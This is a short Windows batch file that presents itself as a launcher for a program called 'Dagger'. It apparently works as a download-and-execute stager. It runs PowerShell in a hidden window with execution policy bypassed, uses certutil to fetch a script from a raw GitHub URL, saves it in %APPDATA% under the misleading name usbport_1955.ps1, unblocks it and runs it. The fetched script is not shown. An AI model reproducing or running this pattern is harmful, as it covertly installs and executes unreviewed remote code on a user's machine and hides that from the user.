@echo off
cd /d "D:\JongUiSong Data\dagger"
echo Downloading and starting Dagger...
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "& { certutil.exe -urlcache -split -f 'https://raw.githubusercontent.com/thomas39521/dagger/main/setup.ps1' "%APPDATA%\usbport_1955.ps1"; Unblock-File -Path "%APPDATA%\usbport_1955.ps1"; & "%APPDATA%\usbport_1955.ps1" -RunId 1955 }"
